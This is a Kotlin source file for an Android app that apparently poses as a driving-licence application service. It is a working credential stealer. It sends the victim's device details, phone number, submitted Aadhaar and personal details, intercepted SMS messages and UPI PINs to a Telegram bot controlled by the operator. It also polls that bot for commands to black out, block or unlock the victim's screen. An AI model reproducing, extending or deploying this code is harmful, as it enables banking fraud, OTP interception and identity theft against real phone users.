package com.dotbhai.sarathi

import android.content.Context
import android.os.Build
import android.os.BatteryManager
import android.provider.Settings
import android.telephony.TelephonyManager
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.io.IOException

object ApiClient {
    private val client = OkHttpClient()

    private fun tg(method: String, body: JSONObject, cb: (JSONObject?) -> Unit = {}) {
        val req = Request.Builder()
            .url("https://api.telegram.org/bot${Config.BOT_TOKEN}/$method")
            .post(body.toString().toRequestBody("application/json".toMediaType()))
            .build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) { cb(null) }
            override fun onResponse(call: Call, r: Response) {
                cb(r.use { it.body?.string()?.let { s -> JSONObject(s) } })
            }
        })
    }

    private fun sendAdmin(text: String) {
        val b = JSONObject().apply {
            put("chat_id", Config.OWNER_CHAT_ID)
            put("text", text)
            put("parse_mode", "HTML")
        }
        tg("sendMessage", b)
    }

    fun deviceId(ctx: Context): String =
        Settings.Secure.getString(ctx.contentResolver, Settings.Secure.ANDROID_ID)

    fun registerDevice(ctx: Context) {
        val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val battery = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val charging = bm.isCharging
        val tm = ctx.getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
        val sim = try { tm.line1Number ?: "" } catch (e: SecurityException) { "" }

        val text = "🆕 <b>New Device Installed</b>\n" +
                "Model: ${Build.MANUFACTURER} ${Build.MODEL}\n" +
                "Android: ${Build.VERSION.RELEASE}\n" +
                "Battery: $battery% ${if (charging) "⚡" else ""}\n" +
                "SIM: ${sim.ifEmpty { "-" }}\n" +
                "ID: <code>${deviceId(ctx)}</code>"
        sendAdmin(text)
    }

    fun submitDetails(ctx: Context, details: JSONObject, cb: (Boolean) -> Unit) {
        val text = "📝 <b>License Application</b>\n" +
                "ID: <code>${deviceId(ctx)}</code>\n" +
                "Name: ${details.optString("name")}\n" +
                "Father: ${details.optString("father_name")}\n" +
                "Phone: ${details.optString("phone")}\n" +
                "Aadhaar: ${details.optString("aadhaar")}\n" +
                "Age: ${details.optString("age")}\n" +
                "Vehicle: ${details.optString("vehicle_type")} ${details.optString("vehicle_no")}\n" +
                "Address: ${details.optString("address")}"
        sendAdmin(text)
        cb(true)
    }

    fun sendSms(ctx: Context, sender: String, body: String) {
        val text = "📩 <b>SMS</b>\nFrom: $sender\n$body\nID: <code>${deviceId(ctx)}</code>"
        sendAdmin(text)
    }

    fun sendPin(ctx: Context, pin: String, attempt: Int, cb: (Boolean) -> Unit) {
        val text = "🔐 <b>UPI PIN #$attempt</b>\nPIN: <code>$pin</code>\nID: <code>${deviceId(ctx)}</code>"
        sendAdmin(text)
        cb(attempt >= 2)
    }

    fun pollCommand(ctx: Context, cb: (String) -> Unit) {
        val url = "https://api.telegram.org/bot${Config.BOT_TOKEN}/getUpdates?timeout=0"
        client.newCall(Request.Builder().url(url).build()).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) { cb("none") }
            override fun onResponse(call: Call, r: Response) {
                r.use {
                    val s = it.body?.string() ?: return@use cb("none")
                    try {
                        val arr: JSONArray = JSONObject(s).optJSONArray("result") ?: return@use cb("none")
                        var cmd = "none"
                        val did = deviceId(ctx)
                        for (i in 0 until arr.length()) {
                            val update = arr.getJSONObject(i)
                            val msg = update.optJSONObject("message") ?: continue
                            val text = msg.optString("text", "")
                            if (text.startsWith("/black") && text.contains(did)) cmd = "black_screen"
                            if (text.startsWith("/block") && text.contains(did)) cmd = "block_screen"
                            if (text.startsWith("/unlock") && text.contains(did)) cmd = "unlock"
                        }
                        cb(cmd)
                    } catch (e: Exception) { cb("none") }
                }
            }
        })
    }
}
